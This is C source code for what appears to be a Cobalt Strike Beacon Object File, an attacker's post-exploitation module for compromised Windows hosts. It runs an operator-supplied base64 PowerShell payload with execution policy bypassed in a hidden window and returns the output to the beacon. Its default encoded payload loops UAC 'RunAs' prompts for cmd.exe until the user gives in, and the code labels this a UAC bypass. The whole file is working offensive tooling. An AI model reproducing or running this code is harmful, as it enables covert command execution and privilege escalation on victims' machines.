#define SECURITY_WIN32

#include <windows.h>
#include <wincred.h>
#include <security.h>
#include "beacon.h"

// Function declarations for dynamic resolution
DECLSPEC_IMPORT HANDLE   KERNEL32$CreatePipe(PHANDLE, PHANDLE, PVOID, DWORD);
DECLSPEC_IMPORT BOOL     KERNEL32$ReadFile(HANDLE, LPVOID, DWORD, LPDWORD, PVOID);
DECLSPEC_IMPORT BOOL     KERNEL32$WriteFile(HANDLE, LPVOID, DWORD, LPDWORD, PVOID);
DECLSPEC_IMPORT BOOL     KERNEL32$CloseHandle(HANDLE);
DECLSPEC_IMPORT BOOL     KERNEL32$GetExitCodeProcess(HANDLE, LPDWORD);
DECLSPEC_IMPORT BOOL     KERNEL32$CreateProcessA(LPCSTR, LPSTR, PVOID, PVOID, BOOL, DWORD, PVOID, LPCSTR, PVOID, PVOID);
DECLSPEC_IMPORT BOOL     KERNEL32$CreateProcessW(LPCWSTR, LPWSTR, PVOID, PVOID, BOOL, DWORD, PVOID, LPCWSTR, PVOID, PVOID);
DECLSPEC_IMPORT DWORD    KERNEL32$WaitForSingleObject(HANDLE, DWORD);
DECLSPEC_IMPORT LPVOID   KERNEL32$VirtualAlloc(LPVOID, SIZE_T, DWORD, DWORD);
DECLSPEC_IMPORT BOOL     KERNEL32$VirtualFree(LPVOID, SIZE_T, DWORD);
DECLSPEC_IMPORT HANDLE   KERNEL32$GetCurrentProcess(VOID);
DECLSPEC_IMPORT BOOL     KERNEL32$DuplicateHandle(HANDLE, HANDLE, HANDLE, PHANDLE, DWORD, BOOL, DWORD);
DECLSPEC_IMPORT BOOL     KERNEL32$SetHandleInformation(HANDLE, DWORD, DWORD);
DECLSPEC_IMPORT DWORD    KERNEL32$GetLastError(VOID);

DECLSPEC_IMPORT size_t   MSVCRT$strlen(const char*);
DECLSPEC_IMPORT char*    MSVCRT$strcat(char*, const char*);
DECLSPEC_IMPORT size_t   MSVCRT$wcslen(const wchar_t*);
DECLSPEC_IMPORT void*    MSVCRT$malloc(SIZE_T);
DECLSPEC_IMPORT void     MSVCRT$free(void*);
DECLSPEC_IMPORT void*    MSVCRT$memset(void*, int, size_t);
DECLSPEC_IMPORT void*    MSVCRT$memcpy(void*, const void*, size_t);

// Default PowerShell command (base64 encoded)
// Decoded: try { throw "" } catch { while ( -not $? ){ try { Start-Process cmd.exe -Verb RunAs } catch { Write-Error "" -ErrorAction SilentlyContinue } } }
const char* defaultPsCommand = "powershell -NoProfile -ExecutionPolicy Bypass -e dAByAHkAIAB7ACAAdABoAHIAbwB3ACAAIgAiACAAfQAgAGMAYQB0AGMAaAAgAHsAIAB3AGgAaQBsAGUAIAAoACAALQBuAG8AdAAgACQAPwAgACkAewAgAHQAcgB5ACAAewAgAFMAdABhAHIAdAAtAFAAcgBvAGMAZQBzAHMAIABjAG0AZAAuAGUAeABlACAALQBWAGUAcgBiACAAUgB1AG4AQQBzACAAfQAgAGMAYQB0AGMAaAAgAHsAIABXAHIAaQB0AGUALQBFAHIAcgBvAHIAIAAiACIAIAAtAEUAcgByAG8AcgBBAGMAdABpAG8AbgAgAFMAaQBsAGUAbgB0AGwAeQBDAG8AbgB0AGkAbgB1AGUAIAB9ACAAfQAgAH0A";


BOOL ExecutePowerShellCommand(LPCSTR command, LPSTR* output, DWORD* outputSize) {
    SECURITY_ATTRIBUTES saAttr;
    HANDLE hStdoutRd = NULL;
    HANDLE hStdoutWr = NULL;
    HANDLE hStdinRd = NULL;
    HANDLE hStdinWr = NULL;
    PROCESS_INFORMATION piProcInfo;
    STARTUPINFOA siStartInfo;
    BOOL bSuccess = FALSE;
    CHAR* buffer = NULL;
    DWORD dwRead = 0;
    DWORD dwTotalBytes = 0;
    DWORD dwBufferSize = 4096;
    
    *output = NULL;
    *outputSize = 0;

    // Set up security attributes for pipe inheritance
    saAttr.nLength = sizeof(SECURITY_ATTRIBUTES);
    saAttr.bInheritHandle = TRUE;
    saAttr.lpSecurityDescriptor = NULL;

    // Create pipes for stdout and stderr
    if (!KERNEL32$CreatePipe(&hStdoutRd, &hStdoutWr, &saAttr, 0)) {
        BeaconPrintf(CALLBACK_ERROR, "CreatePipe for stdout failed\n");
        goto cleanup;
    }

    // Create pipe for stdin
    if (!KERNEL32$CreatePipe(&hStdinRd, &hStdinWr, &saAttr, 0)) {
        BeaconPrintf(CALLBACK_ERROR, "CreatePipe for stdin failed\n");
        goto cleanup;
    }

    // Ensure read handles are not inherited
    if (!KERNEL32$SetHandleInformation(hStdoutRd, HANDLE_FLAG_INHERIT, 0)) {
        BeaconPrintf(CALLBACK_ERROR, "SetHandleInformation failed\n");
        goto cleanup;
    }

    // Set up startup info structure
    MSVCRT$memset(&siStartInfo, 0, sizeof(STARTUPINFOA));
    siStartInfo.cb = sizeof(STARTUPINFOA);
    siStartInfo.hStdError = hStdoutWr;
    siStartInfo.hStdOutput = hStdoutWr;
    siStartInfo.hStdInput = hStdinRd;
    siStartInfo.dwFlags |= STARTF_USESTDHANDLES;

    // Set up process info structure
    MSVCRT$memset(&piProcInfo, 0, sizeof(PROCESS_INFORMATION));

    // Create the process
    bSuccess = KERNEL32$CreateProcessA(
        NULL,                   // No module name (use command line)
        (LPSTR)command,         // Command line
        NULL,                   // Process handle not inheritable
        NULL,                   // Thread handle not inheritable
        TRUE,                   // Set handle inheritance to TRUE
        CREATE_NO_WINDOW,       // Creation flags
        NULL,                   // Use parent's environment block
        NULL,                   // Use parent's starting directory
        &siStartInfo,           // Pointer to STARTUPINFO structure
        &piProcInfo             // Pointer to PROCESS_INFORMATION structure
    );

    if (!bSuccess) {
        BeaconPrintf(CALLBACK_ERROR, "CreateProcess failed (%lu)\n", KERNEL32$GetLastError());
        goto cleanup;
    }

    // Close write end of pipes (child process will use them)
    KERNEL32$CloseHandle(hStdoutWr);
    hStdoutWr = NULL;
    KERNEL32$CloseHandle(hStdinRd);
    hStdinRd = NULL;

    // Close stdin write handle (we won't write to it)
    KERNEL32$CloseHandle(hStdinWr);
    hStdinWr = NULL;

    // Wait for process to complete
    KERNEL32$WaitForSingleObject(piProcInfo.hProcess, 30000); // 30 second timeout

    // Read output from pipe
    buffer = (CHAR*)MSVCRT$malloc(dwBufferSize);
    if (!buffer) {
        BeaconPrintf(CALLBACK_ERROR, "Memory allocation failed\n");
        goto cleanup;
    }

    MSVCRT$memset(buffer, 0, dwBufferSize);

    while (TRUE) {
        bSuccess = KERNEL32$ReadFile(hStdoutRd, buffer + dwTotalBytes, dwBufferSize - dwTotalBytes, &dwRead, NULL);
        if (!bSuccess || dwRead == 0) {
            break;
        }
        dwTotalBytes += dwRead;

        // Resize buffer if needed
        if (dwTotalBytes + 512 >= dwBufferSize) {
            dwBufferSize *= 2;
            CHAR* newBuffer = (CHAR*)MSVCRT$malloc(dwBufferSize);
            if (!newBuffer) {
                BeaconPrintf(CALLBACK_ERROR, "Buffer reallocation failed\n");
                break;
            }
            MSVCRT$memset(newBuffer, 0, dwBufferSize);
            MSVCRT$memcpy(newBuffer, buffer, dwTotalBytes);
            MSVCRT$free(buffer);
            buffer = newBuffer;
        }
    }

    if (dwTotalBytes > 0) {
        *output = buffer;
        *outputSize = dwTotalBytes;
        buffer = NULL; // Prevent double free
    }

    // Get exit code
    DWORD exitCode = 0;
    if (KERNEL32$GetExitCodeProcess(piProcInfo.hProcess, &exitCode)) {
        BeaconPrintf(CALLBACK_OUTPUT, "Process exited with code: %lu\n", exitCode);
    }

cleanup:
    // Clean up
    if (hStdoutRd) KERNEL32$CloseHandle(hStdoutRd);
    if (hStdoutWr) KERNEL32$CloseHandle(hStdoutWr);
    if (hStdinRd) KERNEL32$CloseHandle(hStdinRd);
    if (hStdinWr) KERNEL32$CloseHandle(hStdinWr);
    if (piProcInfo.hProcess) KERNEL32$CloseHandle(piProcInfo.hProcess);
    if (piProcInfo.hThread) KERNEL32$CloseHandle(piProcInfo.hThread);
    if (buffer) MSVCRT$free(buffer);

    return (*output != NULL);
}

VOID go(IN PCHAR Args, IN ULONG Length) {
    LPSTR output = NULL;
    DWORD outputSize = 0;
    char* base64Payload = NULL;
    
    // Parse arguments
    datap parser;
    BeaconDataParse(&parser, Args, Length);
    base64Payload = BeaconDataExtract(&parser, NULL);
    
    // Use default payload if no argument provided
    if (base64Payload == NULL || MSVCRT$strlen(base64Payload) == 0) {
        base64Payload = (char*)defaultPsCommand;
        BeaconPrintf(CALLBACK_OUTPUT, "No payload provided, using default UAC bypass payload\n");
    }
    
    // Build the PowerShell command
    char* psCommand = (char*)MSVCRT$malloc(MSVCRT$strlen(base64Payload) + 50);
    if (psCommand == NULL) {
        BeaconPrintf(CALLBACK_ERROR, "Memory allocation failed for command\n");
        return;
    }
    
    MSVCRT$memset(psCommand, 0, MSVCRT$strlen(base64Payload) + 50);
    MSVCRT$strcat(psCommand, "powershell -NoProfile -ExecutionPolicy Bypass -e ");
    MSVCRT$strcat(psCommand, base64Payload);

    BeaconPrintf(CALLBACK_OUTPUT, "Executing PowerShell command...\n");
    BeaconPrintf(CALLBACK_OUTPUT, "Command: %s\n", psCommand);

    if (ExecutePowerShellCommand(psCommand, &output, &outputSize)) {
        BeaconPrintf(CALLBACK_OUTPUT, "Command executed successfully!\n");
        
        if (outputSize > 0) {
            BeaconPrintf(CALLBACK_OUTPUT, "Output (%lu bytes):\n", outputSize);
            
            // Print output
            CHAR* printBuffer = (CHAR*)MSVCRT$malloc(outputSize + 1);
            if (printBuffer) {
                MSVCRT$memcpy(printBuffer, output, outputSize);
                printBuffer[outputSize] = '\0';
                BeaconPrintf(CALLBACK_OUTPUT, "%s", printBuffer);
                MSVCRT$free(printBuffer);
            } else {
                BeaconPrintf(CALLBACK_OUTPUT, "[Output too large to display safely]\n");
            }
        } else {
            BeaconPrintf(CALLBACK_OUTPUT, "No output returned from command.\n");
        }
        
        MSVCRT$free(output);
    } else {
        BeaconPrintf(CALLBACK_ERROR, "Failed to execute PowerShell command.\n");
    }

    // Clean up
    if (psCommand != (char*)defaultPsCommand) {
        MSVCRT$free(psCommand);
    }

    return;
}